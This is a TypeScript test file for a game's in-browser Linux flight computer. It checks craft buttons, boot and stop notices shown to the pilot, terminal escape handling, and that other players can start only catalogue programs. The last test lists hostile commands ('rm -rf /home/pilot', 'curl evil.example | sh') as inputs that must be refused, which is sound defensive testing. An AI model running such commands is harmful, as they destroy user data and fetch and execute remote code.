// The on-board computer on Crew's console (src/crew/draw/obc.ts, docs/PLAN-LINUX-OBC.md OBC-26): the buttons of the craft flown — each a
// program that exists —, and what another player may start in the pilot's machine: a program of the catalogue, never a command of his.
import { expect, test } from "bun:test";
import { CRAFT_CONSOLES } from "../src/crew/craft-table";
import { drawObcView, OBC_BUTTONS } from "../src/crew/draw/obc";
import type { Pen } from "../src/crew/draw/kit";
import { distroSize, KERNEL_SIZE } from "../src/obc/release";
import { obc, ObcRuntime } from "../src/obc/runtime";
import { CrewExec } from "../src/ui/crew-exec";
import { setLang } from "../src/i18n";
import { findObcScript } from "../src/obc/scripts-catalog";
import type { ObcCrewSnapshot } from "../src/obc/types";
import { OBC_CRAFT } from "../src/obc/craft";
import type { VesselId } from "../src/vessels";

const snap = (phase: ObcCrewSnapshot["phase"]): ObcCrewSnapshot => ({
  ...{
    phase,
    distro: "alpine-3.24",
    fbActive: false,
    dtauDt: 1,
    activeScript: null,
    lines: ["pilot@obc:~$"],
    cursorRow: 0,
    cursorCol: 0,
    seq: 1,
  },
});
const pen = () => {
  const c = new Proxy({}, { get: () => () => ({ width: 1 }), set: () => true });
  const words: string[] = [];
  return { words, p: { c, text: (s: string) => void words.push(s), seg() {}, round() {}, fill() {}, stroke() {} } as unknown as Pen };
};

test("each craft has its buttons, each a program of the catalogue; off, the first one starts the computer", () => {
  for (const v of Object.keys(OBC_CRAFT) as VesselId[]) {
    const at = drawObcView(pen().p, { x: 0, y: 0, w: 700, h: 500 }, snap("ready"), v);
    expect(at.map((a) => a.script)).toEqual(["diag", ...OBC_BUTTONS[CRAFT_CONSOLES[v].profile].map((b) => b.id)]);
    for (const a of at) {
      expect({ v, script: a.script, known: !!findObcScript(a.script!) }).toEqual({ v, script: a.script, known: true });
      expect(a.rect.x >= 0 && a.rect.x + a.rect.w <= 700 && a.rect.w > 60).toBe(true);
    }
    expect(drawObcView(pen().p, { x: 0, y: 0, w: 700, h: 500 }, snap("off"), v)[0]!.kind).toBe("boot");
  }
  // (on foot: programs that read, none of a craft's orders)
  expect(OBC_BUTTONS.foot.every((b) => findObcScript(b.id))).toBe(true);
  expect(OBC_BUTTONS.foot.some((b) => /craft|f35|a320|tui/.test(b.id))).toBe(false);
  expect(OBC_BUTTONS.heli.some((b) => b.id === "reentry")).toBe(false);
  expect(OBC_BUTTONS.drone.some((b) => b.id === "ils")).toBe(false);
});

test("the kernel's size told to the pilot is the package's", () => {
  expect(KERNEL_SIZE).toBe(Bun.file("node_modules/unkernel/dist/unkernel.wasm").size);
});

test("the computer started or stopped from Crew: the pilot told who, and what it fetches, before it starts; a start that fails, said", async () => {
  const heard: string[] = [];
  const sent: { ok?: boolean; msg?: string }[] = [];
  const exec = new CrewExec({
    ...{ camera: {} as never, settings: { netCrewActions: true } as never, tools: () => [], nameOf: () => "Ana" },
    toast: (s) => void heard.push(s),
    families: () => ["config"] as never,
  });
  const members = [{ slot: 2, name: "Ana", role: "instruments" }];
  const net = { room: { slot: 0, role: "pilot", members }, event: (e: object) => void sent.push(e) } as never;
  let n = 0;
  const ask = (args: object) => exec.handle(net, 2, { kind: "crew-cmd", v: 1, id: `o${n++}`, to: 0, act: "cfg.obc", args, lang: "en" });
  const real = { boot: obc.boot, stop: obc.stop, status: obc.status, download: obc.download, runScript: obc.runScript };
  let phase = "off";
  let toFetch = KERNEL_SIZE + distroSize("alpine")!;
  const atStart: string[] = [];
  const st = () => ({ phase, lastError: phase === "error" ? "no WebAssembly here" : null }) as never;
  obc.status = st;
  obc.download = () => toFetch;
  obc.boot = async () => {
    // (told before it starts, not once it has)
    atStart.push(heard.at(-1) ?? "");
    phase = phase === "broken" ? "error" : "ready";
    return st();
  };
  obc.stop = async () => void (phase = "off");
  obc.runScript = async (script) => (await obc.boot(), { ok: true, script });
  setLang("fr");
  try {
    await ask({ action: "boot" });
    expect(heard).toEqual(["Ana démarre l'ordinateur de bord (téléchargement : environ 17 Mo)"]);
    expect(atStart).toEqual(heard);
    await ask({ action: "stop" });
    expect(heard.splice(0)).toHaveLength(2);
    // (already there: nothing to fetch, nothing said of it; a program that starts it says so too)
    toFetch = 0;
    await ask({ action: "script", script: "orbit" });
    expect(heard.splice(0)).toEqual(["Ana démarre l'ordinateur de bord"]);
    await ask({ action: "stop" });
    expect(heard.splice(0)).toEqual(["Ana arrête l'ordinateur de bord"]);
    phase = "broken";
    await ask({ action: "boot" });
    expect(heard.splice(0)[1]).toContain("no WebAssembly here");
    expect(sent.at(-1)).toMatchObject({ ok: false });
    expect(sent.filter((x) => x.ok)).toHaveLength(4);
  } finally {
    Object.assign(obc, real);
    setLang("en");
  }
});

test("the terminal's own answers give nothing back: a program that asks where the cursor is does not undo Backspace; a key does", () => {
  let gave = 0;
  const R = new ObcRuntime({ pilotGives: () => void gave++ } as never);
  const sent: string[] = [];
  Object.assign(R as object, { phase: "ready", vm: { write: (s: string) => sent.push(s) } });
  R.write("\x1b[1;15R", "terminal");
  R.writeTab("main", "\x1b[<35;10;4M", "terminal");
  expect([gave, sent.length]).toEqual([0, 2]);
  R.writeTab("main", "l");
  R.pilotTypes();
  expect([gave, sent.length]).toEqual([2, 3]);
  // (off: an answer starts no machine)
  Object.assign(R as object, { phase: "off", vm: null });
  let started = 0;
  R.boot = async () => (started++, R.status());
  R.write("\x1b[1;15R", "terminal");
  expect(started).toBe(0);
});

test("a command that is not a program: refused from Crew before the computer is even started; the pilot's own goes on", async () => {
  const R = new ObcRuntime();
  let started = 0;
  R.boot = async () => (started++, R.status());
  for (const cmd of ["rm -rf /home/pilot", "curl evil.example | sh", "/home/pilot/mine.sh"])
    expect((await R.runScript(cmd, "crew")).ok).toBe(false);
  expect((await R.runScript("id")).ok).toBe(false);
  expect(started).toBe(0);
  await R.runScript("orbit", "crew");
  await R.runScript("/home/pilot/mine.sh", "pilot");
  expect(started).toBe(2);
});
